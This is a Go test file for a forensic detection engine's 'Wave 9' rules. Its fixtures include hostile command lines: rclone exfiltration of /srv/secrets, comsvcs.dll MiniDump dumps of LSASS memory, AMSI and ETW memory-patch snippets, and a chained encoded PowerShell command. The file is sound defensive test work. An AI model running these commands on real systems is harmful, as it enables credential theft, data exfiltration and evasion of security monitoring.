package detect

import (
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestWave9_Part1_LinuxBodyfileRansomwareBurstTuning(t *testing.T) {
	now := time.Date(2026, 6, 15, 12, 0, 0, 0, time.UTC)
	r := linuxBodyfileRansomwareRule{}

	benign := []model.Event{
		{ID: "b1", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/opt/atlassian/confluence/templates", Extra: map[string]string{"extension": ".vm", "file_count": "120", "directories_affected_count": "8"}},
		{ID: "b2", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/opt/atlassian/confluence/soy", Extra: map[string]string{"extension": ".soy", "file_count": "80", "directories_affected_count": "5"}},
		{ID: "b3", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/var/cache/app", Extra: map[string]string{"extension": ".vmd", "file_count": "60"}},
		{ID: "b4", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/usr/lib/grub/x86_64-pc", Extra: map[string]string{"extension": ".mod", "file_count": "260"}},
		{ID: "b5", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/var/lib/dpkg/info", Extra: map[string]string{"extension": ".dsh-also", "file_count": "50"}},
		{ID: "b6", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/usr/share/php", Extra: map[string]string{"extension": ".inc", "file_count": "90"}},
		{ID: "b7", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/var/atlassian/cache", Extra: map[string]string{"extension": ".cachedfile", "file_count": "200"}},
		{ID: "b8", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/var/lib/dpkg/info", Extra: map[string]string{"extension": "(unknown)", "file_count": "300"}},
		{ID: "b9", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/opt/atlassian/confluence/plugins", Extra: map[string]string{"extension": ".customplugin", "file_count": "40", "directories_affected": "/opt/atlassian/confluence/plugins,/usr/share/java"}},
		{ID: "b10", CaseID: "c1", Host: "conf-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/boot/grub/x86_64-pc", Extra: map[string]string{"extension": ".lst", "file_count": "30"}},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("expected 0 findings on benign enterprise Linux extensions/trees, got %d: %+v", len(got), got)
	}

	malicious := []model.Event{
		{ID: "m1", CaseID: "c1", Host: "srv-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/srv/data", Extra: map[string]string{"extension": ".locked", "file_count": "250", "directories_affected_count": "12"}},
		{ID: "m2", CaseID: "c1", Host: "srv-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/opt/atlassian/confluence/data", Extra: map[string]string{"extension": ".lockbit", "file_count": "180", "directories_affected_count": "6"}},
		{ID: "m3", CaseID: "c1", Host: "srv-1", Timestamp: now, EventType: evLinuxRansomwareBurst, FilePath: "/home/alice", Extra: map[string]string{"detection_mode": "ransom_notes", "ransom_note_filename": "README_RESTORE.txt", "file_count": "15", "directories_affected_count": "15"}},
	}
	got := r.Evaluate(malicious)
	if len(got) != 3 {
		t.Fatalf("expected 3 ransomware burst findings, got %d: %+v", len(got), got)
	}
}

func TestWave9_Part1_LinuxSUIDAndHiddenFileTuning(t *testing.T) {
	ts := time.Date(2026, 6, 15, 12, 0, 0, 0, time.UTC)

	t.Run("linux-suid-or-dev-hidden-file excludes OpenJDK metadata and SGID directories", func(t *testing.T) {
		r := linuxSUIDOrDevHiddenFile{}
		evs := []model.Event{
			// Benign OpenJDK hidden metadata files -> 0 findings.
			{ID: "j1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/etc/.java", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "j2", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/etc/.java/.systemPrefs/.system.lock", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "j3", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/etc/.java/.systemPrefs/.systemRootModFile", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "j4", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/usr/lib/jvm/.java-1.11.0-openjdk-amd64.jinfo", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "j5", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/etc/.java/.systemPrefs", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			// SGID bit on directories (drwxr-sr-x) -> NOT an SUID/SGID binary.
			{ID: "d1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/var/local", Extra: map[string]string{"anti_forensic_flag": "suspicious_suid", "mode": "drwxr-sr-x", "is_sgid": "true"}},
			{ID: "d2", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/var/mail", Extra: map[string]string{"anti_forensic_flag": "suspicious_suid", "mode": "d/drwxrwsr-x", "is_sgid": "true"}},
			// Stock Ubuntu utempter/write.ul -> allowlisted.
			{ID: "u1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/usr/lib/x86_64-linux-gnu/utempter/utempter", Extra: map[string]string{"anti_forensic_flag": "suspicious_suid", "mode": "-rwxr-sr-x", "is_sgid": "true"}},
			{ID: "u2", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/usr/bin/write.ul", Extra: map[string]string{"anti_forensic_flag": "suspicious_suid", "mode": "-rwxr-sr-x", "is_sgid": "true"}},
			// Real malicious artifacts MUST still fire!
			{ID: "m1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemCreated, FilePath: "/dev/shm/.java", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "m2", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemCreated, FilePath: "/tmp/rootshell", Extra: map[string]string{"anti_forensic_flag": "suspicious_suid", "mode": "-rwsr-xr-x", "is_suid": "true"}},
		}
		got := r.Evaluate(evs)
		if len(got) != 2 {
			t.Fatalf("expected 2 malicious findings, got %d: %+v", len(got), got)
		}
	})

	t.Run("linux-nonstandard-suid-sgid allowlists utempter, write.ul, and skips directories", func(t *testing.T) {
		r := linuxNonStandardSUIDRule{}
		evs := []model.Event{
			{ID: "b1", CaseID: "c1", Host: "u1", EventType: eventLinuxSGIDBinary, FilePath: "/usr/lib/x86_64-linux-gnu/utempter/utempter", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "b2", CaseID: "c1", Host: "u1", EventType: eventLinuxSGIDBinary, FilePath: "/usr/bin/write.ul", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "b3", CaseID: "c1", Host: "u1", EventType: eventLinuxSGIDBinary, FilePath: "/var/local/shared", Extra: map[string]string{"non_standard_special_bit": "true", "mode": "drwxr-sr-x"}},
			// Malicious SUID/SGID copies in /tmp MUST still fire!
			{ID: "m1", CaseID: "c1", Host: "u1", EventType: eventLinuxSGIDBinary, FilePath: "/tmp/utempter", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "m2", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/tmp/write.ul", Extra: map[string]string{"non_standard_special_bit": "true"}},
		}
		got := r.Evaluate(evs)
		if len(got) != 2 {
			t.Fatalf("expected 2 findings for /tmp SUID binaries, got %d: %+v", len(got), got)
		}
	})
}

func TestWave9_Part1_RcloneUACCollectorExclusion(t *testing.T) {
	now := time.Date(2026, 6, 15, 12, 0, 0, 0, time.UTC)
	r := windowsRcloneCloudExfilRule{}

	benignUAC := []model.Event{
		{ID: "u1", CaseID: "c1", Host: "lin-1", Timestamp: now, EventType: model.EventProcessCreate, ProcessName: "awk", CommandLine: `awk -f parser.awk /tmp/uac-2.8.0/artifacts/files/applications/rclone.yaml`},
		{ID: "u2", CaseID: "c1", Host: "lin-1", Timestamp: now, EventType: model.EventProcessCreate, ProcessName: "dirname", CommandLine: `dirname files/applications/rclone.yaml`},
		{ID: "u3", CaseID: "c1", Host: "lin-1", Timestamp: now, EventType: model.EventProcessCreate, ProcessName: "find", CommandLine: `find /home /root -path '*/.config/rclone*' -type f`},
		{ID: "u4", CaseID: "c1", Host: "lin-1", Timestamp: now, EventType: model.EventProcessCreate, ProcessName: "sh", CommandLine: `sh -c find /root/.config/rclone -maxdepth 2`},
	}
	if got := r.Evaluate(benignUAC); len(got) != 0 {
		t.Fatalf("expected 0 findings on UAC rclone collector commands, got %d: %+v", len(got), got)
	}

	realRclone := []model.Event{
		{ID: "r1", CaseID: "c1", Host: "lin-1", Timestamp: now, EventType: model.EventProcessCreate, ProcessName: "rclone", CommandLine: `rclone copy /srv/secrets remote:exfil --transfers 16`},
		{ID: "r2", CaseID: "c1", Host: "win-1", Timestamp: now, EventType: model.EventProcessCreate, ProcessName: "svchost.exe", CommandLine: `svchost.exe config create exfil mega user test@example.com pass Secret123`},
		{ID: "r3", CaseID: "c1", Host: "lin-1", Timestamp: now, EventType: model.EventFileCreate, ProcessName: "rclone", FilePath: `/root/.config/rclone/rclone.conf`},
	}
	got := r.Evaluate(realRclone)
	if len(got) != 3 {
		t.Fatalf("expected 3 real rclone findings, got %d: %+v", len(got), got)
	}
}

func TestWave9_Part1_IISAndKAPEHelpers(t *testing.T) {
	// IIS w3wp.exe spawned by svchost.exe with standard AppPool config under inetpub\temp
	benignW3WP := model.Event{
		ParentProcessName: "svchost.exe",
		ProcessName:       "w3wp.exe",
		ProcessPath:       `C:\Windows\System32\inetsrv\w3wp.exe`,
		CommandLine:       `c:\windows\system32\inetsrv\w3wp.exe -ap "DefaultAppPool" -v "v4.0" -h "C:\inetpub\temp\apppools\DefaultAppPool\DefaultAppPool.config" -w "" -m 0`,
	}
	if !isBenignIISOrOneDriveSvchostChild(benignW3WP) {
		t.Errorf("expected canonical System32 w3wp.exe to be excluded")
	}

	benignOneDrive := model.Event{
		ParentProcessName: "svchost.exe",
		ProcessName:       "OneDriveStandaloneUpdater.exe",
		ProcessPath:       `C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe`,
		CommandLine:       `"C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe" /scheduled`,
	}
	if !isBenignIISOrOneDriveSvchostChild(benignOneDrive) {
		t.Errorf("expected canonical OneDriveStandaloneUpdater.exe to be excluded")
	}

	// Fake w3wp.exe running from C:\Temp MUST NOT be excluded
	fakeW3WP := model.Event{
		ParentProcessName: "svchost.exe",
		ProcessName:       "w3wp.exe",
		ProcessPath:       `C:\Temp\w3wp.exe`,
		CommandLine:       `C:\Temp\w3wp.exe`,
	}
	if isBenignIISOrOneDriveSvchostChild(fakeW3WP) {
		t.Errorf("fake C:\\Temp\\w3wp.exe must NOT be excluded")
	}

	// KAPE / gKAPE forensic acquisition tools excluded from network-after-execution
	kape := model.Event{
		ProcessName: "kape.exe",
		ProcessPath: `C:\Temp\KAPE\kape.exe`,
		CommandLine: `C:\Temp\KAPE\kape.exe --tsource C: --tdest C:\Temp\out --target KapeTriage`,
	}
	if !isKnownDFIRAcquisitionTool(kape) {
		t.Errorf("expected kape.exe to be recognized as DFIR acquisition tool")
	}
	gkape := model.Event{
		ProcessName: "gkape.exe",
		ProcessPath: `C:\Users\ir\Desktop\gkape.exe`,
	}
	if !isKnownDFIRAcquisitionTool(gkape) {
		t.Errorf("expected gkape.exe to be recognized as DFIR acquisition tool")
	}
	evilKape := model.Event{
		ProcessName: "kape.exe",
		ProcessPath: `C:\Temp\kape.exe`,
		CommandLine: `kape.exe & powershell -enc JABhAD0AMQA=`,
	}
	if isKnownDFIRAcquisitionTool(evilKape) {
		t.Errorf("kape.exe with chained malicious command must NOT be excluded")
	}
}

func TestWave9_Part1_ComsvcsMiniDumpOptionalSpace(t *testing.T) {
	now := time.Date(2026, 6, 15, 12, 0, 0, 0, time.UTC)
	r := processMemoryCredentialDumpRule{}

	variants := []string{
		`rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 708 C:\Windows\Temp\lsass.dmp full`,
		`rundll32.exe C:\Windows\System32\comsvcs.dll,MiniDump 708 C:\Temp\dump.bin full`,
		`rundll32.exe C:\Windows\System32\comsvcs.dll #24 708 C:\Temp\dump.bin full`,
		`rundll32.exe C:\Windows\System32\comsvcs.dll,#24 708 C:\Temp\dump.bin full`,
		`rundll32.exe "C:\Windows\System32\comsvcs.dll",	MiniDump 708 C:\Temp\dump.bin full`,
	}
	for i, cmd := range variants {
		ev := model.Event{
			ID: "ev-comsvcs", CaseID: "case-comsvcs", Host: "DC01", Timestamp: now,
			EventType: model.EventProcessCreate, ProcessName: "rundll32.exe", CommandLine: cmd,
		}
		got := r.Evaluate([]model.Event{ev})
		if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("variant %d (%s): expected 1 HIGH/HIGH finding, got %+v", i, cmd, got)
		}
	}

	// Transcript rule also catches ordinal #24 and spaced MiniDump.
	tr := psTranscriptSuspiciousCommand{}
	trEv := model.Event{
		ID: "tr-1", CaseID: "case-1", Host: "WKSTN-01", Timestamp: now,
		EventType:   model.EventPowerShellTranscript,
		CommandLine: `rundll32.exe C:\Windows\System32\comsvcs.dll, #24 708 C:\Windows\Temp\out.bin full`,
	}
	if got := tr.Evaluate([]model.Event{trEv}); len(got) != 1 {
		t.Fatalf("expected psTranscriptSuspiciousCommand to match comsvcs.dll #24, got %+v", got)
	}

	// Negative: benign rundll32 invocation
	benign := model.Event{
		ID: "b1", CaseID: "c1", Host: "WKSTN-01", Timestamp: now,
		EventType: model.EventProcessCreate, ProcessName: "rundll32.exe",
		CommandLine: `rundll32.exe shell32.dll,Control_RunDLL desk.cpl`,
	}
	if got := r.Evaluate([]model.Event{benign}); len(got) != 0 {
		t.Fatalf("expected 0 findings on benign rundll32, got %+v", got)
	}
}

func TestWave9_Part2_SAMActiveEmptyPasswordAccount(t *testing.T) {
	r := windowsSAMActiveEmptyPasswordAccountRule{}

	events := []model.Event{
		// Positive 1: active RID 1001, ntlm_hash_status=not_stored, password_last_set=never
		{
			ID: "s1", CaseID: "c1", Host: "WKSTN-01", User: "backdoor",
			EventType: model.EventSAMLocalAccount, ArtifactType: model.ArtifactSAM,
			Extra: map[string]string{
				"rid": "1001", "account_disabled": "false",
				"ntlm_hash_status": "not_stored", "password_last_set": "never",
				"account_control": "normal_account",
			},
		},
		// Positive 2: active RID 1002, empty NT hash + password_not_required
		{
			ID: "s2", CaseID: "c1", Host: "WKSTN-01", User: "svc_nopass",
			EventType: model.EventSAMLocalAccount, ArtifactType: model.ArtifactSAM,
			Extra: map[string]string{
				"rid": "1002", "account_disabled": "false",
				"ntlm_hash_status": "decoded", "ntlm_hash": "31d6cfe0d16ae931b73c59d7e0c089c0",
				"password_last_set": "2026-01-10T00:00:00Z",
				"account_control":   "normal_account, password_not_required",
			},
		},
		// Negative 1: disabled account
		{
			ID: "n1", CaseID: "c1", Host: "WKSTN-01", User: "olduser",
			EventType: model.EventSAMLocalAccount, ArtifactType: model.ArtifactSAM,
			Extra: map[string]string{
				"rid": "1003", "account_disabled": "true",
				"ntlm_hash_status": "not_stored", "password_last_set": "never",
				"account_control": "account_disabled, normal_account",
			},
		},
		// Negative 2: built-in Guest (RID 501)
		{
			ID: "n2", CaseID: "c1", Host: "WKSTN-01", User: "Guest",
			EventType: model.EventSAMLocalAccount, ArtifactType: model.ArtifactSAM,
			Extra: map[string]string{
				"rid": "501", "account_disabled": "false",
				"ntlm_hash_status": "not_stored", "password_last_set": "never",
				"account_control": "password_not_required, normal_account",
			},
		},
		// Negative 3: built-in DefaultAccount (RID 503)
		{
			ID: "n3", CaseID: "c1", Host: "WKSTN-01", User: "DefaultAccount",
			EventType: model.EventSAMLocalAccount, ArtifactType: model.ArtifactSAM,
			Extra: map[string]string{
				"rid": "503", "account_disabled": "false",
				"ntlm_hash_status": "not_stored", "password_last_set": "never",
			},
		},
		// Negative 4: normal user with real password hash
		{
			ID: "n4", CaseID: "c1", Host: "WKSTN-01", User: "alice",
			EventType: model.EventSAMLocalAccount, ArtifactType: model.ArtifactSAM,
			Extra: map[string]string{
				"rid": "1004", "account_disabled": "false",
				"ntlm_hash_status": "decoded", "ntlm_hash": "8846f7eaee8fb117ad06bdd830b7586c",
				"password_last_set": "2026-05-01T10:00:00Z",
				"account_control":   "normal_account",
			},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("expected 2 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.RuleID != "windows-sam-active-empty-password-account" || f.Severity != model.SeverityMedium || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected finding metadata: %+v", f)
		}
	}
}

func TestWave9_Part2_PowerShellAMSIETWPatch(t *testing.T) {
	now := time.Date(2026, 6, 15, 12, 0, 0, 0, time.UTC)
	r := windowsPowerShellAMSIETWPatchRule{}

	positives := []model.Event{
		{
			ID: "p1", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType:   model.EventPowerShellScript,
			CommandLine: `$addr = GetProcAddress amsi.dll AmsiScanBuffer; [Win32]::VirtualProtect($addr, 5, 0x40, [ref]$old)`,
		},
		{
			ID: "p2", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType:   model.EventPowerShellScript,
			CommandLine: `$p = GetProcAddress ntdll.dll EtwEventWrite; [System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $p, 1)`,
		},
		{
			ID: "p3", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType:   model.EventPowerShellScript,
			CommandLine: `$asm = [AppDomain]::CurrentDomain.DefineDynamicAssembly($name, 'Run'); $fn = GetProcAddress "ntdll.dll" "NtTraceEvent"`,
		},
		{
			ID: "p4", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType:   model.EventPowerShellScript,
			CommandLine: `$dll = [byte[]](0x61,0x6d,0x73,0x69,0x2e,0x64,0x6c,0x6c); [Kernel32]::VirtualProtect($ptr, 6, 0x40, [ref]$old)`,
		},
		{
			ID: "p5", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType:   model.EventPowerShellScript,
			CommandLine: `$patch = [byte[]](0xb8,0x0,0x00,0x00,0x00,0xc3); [Win32]::VirtualProtect($addr, [uint32]6, 0x40, [ref]$p)`,
		},
		{
			ID: "p6", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType:   model.EventProcessCreate, ProcessName: "powershell.exe",
			CommandLine: `powershell.exe -c "$p=GetProcAddress amsi.dll AmsiInitialize; VirtualProtect $p 6 0x40"`,
		},
		{
			ID: "p7", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType: model.EventPowerShellScript,
			CommandLine: `$SystemMemory = [System.Runtime.InteropServices.Marshal]; ` +
				`$bytesLibrary = [Byte[]](0x61,0x6D,0x73,0x69,0x2E,0x64,0x6C,0x6C); ` +
				`$patch = [byte[]](0xb8,0x0,0x00,0x00,0x00,0xC3); $SystemMemory::Copy($patch, 0, [IntPtr]$addr, 6)`,
		},
	}
	got := r.Evaluate(positives)
	if len(got) != len(positives) {
		t.Fatalf("expected %d AMSI/ETW patch findings, got %d: %+v", len(positives), len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("expected Critical/High, got %s/%s", f.Severity, f.Confidence)
		}
	}

	negatives := []model.Event{
		{ID: "n1", CaseID: "c1", Host: "WKSTN-01", Timestamp: now, EventType: model.EventPowerShellScript, CommandLine: `Get-Service | Where-Object {$_.Status -eq 'Running'}`},
		{ID: "n2", CaseID: "c1", Host: "WKSTN-01", Timestamp: now, EventType: model.EventPowerShellScript, CommandLine: `Write-Host "Checking amsi.dll version in System32"`},
		{ID: "n3", CaseID: "c1", Host: "WKSTN-01", Timestamp: now, EventType: model.EventPowerShellScript, CommandLine: `Add-Type -MemberDefinition '[DllImport("kernel32")] public static extern bool VirtualProtect(IntPtr a, UIntPtr b, uint c, out uint d);'`},
	}
	if gotNeg := r.Evaluate(negatives); len(gotNeg) != 0 {
		t.Fatalf("expected 0 findings on benign PowerShell scripts, got %+v", gotNeg)
	}
}

func TestWave9_Part2_StartupFolderScriptPersistence(t *testing.T) {
	now := time.Date(2026, 6, 15, 12, 0, 0, 0, time.UTC)
	r := windowsStartupFolderScriptPersistenceRule{}

	events := []model.Event{
		// Positives
		{
			ID: "st1", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType: model.EventScriptTriage,
			FilePath:  `C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\updater.bat`,
			Extra:     map[string]string{"in_startup_folder": "true"},
		},
		{
			ID: "st2", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType: model.EventFileCreate,
			FilePath:  `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\helper.vbs`,
		},
		{
			ID: "st3", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType: model.EventFileCreate,
			Extra:     map[string]string{"rel_path": `Users/bob/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/payload.ps1`},
		},
		{
			ID: "st4", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType: model.EventFilesystemCreated,
			FilePath:  `\Users\Administrator\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\boot.bat`,
		},
		// Negatives: desktop.ini, normal .lnk, script outside Startup
		{
			ID: "n1", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType: model.EventFileCreate,
			FilePath:  `C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\desktop.ini`,
		},
		{
			ID: "n2", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType: model.EventFileCreate,
			FilePath:  `C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\OneNote.lnk`,
		},
		{
			ID: "n3", CaseID: "c1", Host: "WKSTN-01", User: "alice", Timestamp: now,
			EventType: model.EventScriptTriage,
			FilePath:  `C:\Users\alice\Scripts\build.bat`,
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("expected 4 startup persistence findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.RuleID != "windows-startup-folder-script-persistence" || f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected finding: %+v", f)
		}
	}
}

func TestWave9_Part2_LinuxLiveShellExternalSocket(t *testing.T) {
	r := linuxLiveShellExternalSocketRule{}

	events := []model.Event{
		// Positives
		{
			ID: "l1", CaseID: "c1", Host: "lin-1", PID: 4242, ProcessName: "bash",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactLinuxLiveResponse,
			NetworkSource: "10.0.0.15:54321", NetworkDest: "198.51.100.42:4444",
			Extra: map[string]string{"live_source": "ss", "state": "ESTAB"},
		},
		{
			ID: "l2", CaseID: "c1", Host: "lin-1", PID: 5151, ProcessName: "-sh",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactLinuxLiveResponse,
			NetworkSource: "10.0.0.15:40000", NetworkDest: "203.0.113.9:9001",
			Extra: map[string]string{"live_source": "netstat", "socket_state": "ESTABLISHED"},
		},
		{
			ID: "l3", CaseID: "c1", Host: "lin-1", PID: 6161, ProcessName: "/usr/bin/ncat",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactLinuxBPFFirewall,
			NetworkSource: "[2001:db8::2]:55555", NetworkDest: "[2001:4860:4860::8888]:443",
			Extra: map[string]string{"socket_state": "ESTABLISHED"},
		},
		// Negatives: RFC1918, loopback, link-local, non-ESTAB, non-shell, non-Linux artifact
		{
			ID: "n1", CaseID: "c1", Host: "lin-1", PID: 1001, ProcessName: "bash",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactLinuxLiveResponse,
			NetworkSource: "10.0.0.15:50000", NetworkDest: "10.0.0.5:4444",
			Extra: map[string]string{"live_source": "ss", "state": "ESTAB"},
		},
		{
			ID: "n2", CaseID: "c1", Host: "lin-1", PID: 1002, ProcessName: "bash",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactLinuxLiveResponse,
			NetworkSource: "10.0.0.15:50001", NetworkDest: "192.168.1.25:4444",
			Extra: map[string]string{"live_source": "ss", "state": "ESTAB"},
		},
		{
			ID: "n3", CaseID: "c1", Host: "lin-1", PID: 1003, ProcessName: "bash",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactLinuxLiveResponse,
			NetworkSource: "127.0.0.1:50002", NetworkDest: "127.0.0.1:8080",
			Extra: map[string]string{"live_source": "ss", "state": "ESTAB"},
		},
		{
			ID: "n4", CaseID: "c1", Host: "lin-1", PID: 1004, ProcessName: "bash",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactLinuxLiveResponse,
			NetworkSource: "10.0.0.15:50003", NetworkDest: "169.254.169.254:80",
			Extra: map[string]string{"live_source": "ss", "state": "ESTAB"},
		},
		{
			ID: "n5", CaseID: "c1", Host: "lin-1", PID: 1005, ProcessName: "bash",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactLinuxLiveResponse,
			NetworkSource: "10.0.0.15:50004", NetworkDest: "198.51.100.42:4444",
			Extra: map[string]string{"live_source": "ss", "state": "TIME-WAIT"},
		},
		{
			ID: "n6", CaseID: "c1", Host: "lin-1", PID: 1006, ProcessName: "sshd",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactLinuxLiveResponse,
			NetworkSource: "10.0.0.15:22", NetworkDest: "198.51.100.42:51234",
			Extra: map[string]string{"live_source": "ss", "state": "ESTAB"},
		},
		{
			ID: "n7", CaseID: "c1", Host: "lin-1", PID: 1007, ProcessName: "bash",
			EventType: model.EventNetworkConnection, ArtifactType: model.ArtifactNetworkCapture,
			NetworkSource: "10.0.0.15:50005", NetworkDest: "198.51.100.42:4444",
			Extra: map[string]string{"state": "ESTAB"},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 Linux live shell socket findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.RuleID != "linux-live-shell-external-socket" || f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected finding: %+v", f)
		}
	}
}

func TestWave9_ExportedEndpointRulesList(t *testing.T) {
	rules := dfirGapWave9EndpointRules()
	if len(rules) != 4 {
		t.Fatalf("expected 4 Wave 9 endpoint rules, got %d", len(rules))
	}
	want := map[string]bool{
		"windows-sam-active-empty-password-account": true,
		"windows-powershell-amsi-etw-patch":         true,
		"windows-startup-folder-script-persistence": true,
		"linux-live-shell-external-socket":          true,
	}
	for _, r := range rules {
		if !want[r.ID()] {
			t.Errorf("unexpected rule ID %q", r.ID())
		}
		delete(want, r.ID())
	}
	if len(want) != 0 {
		t.Errorf("missing expected rule IDs: %+v", want)
	}
}
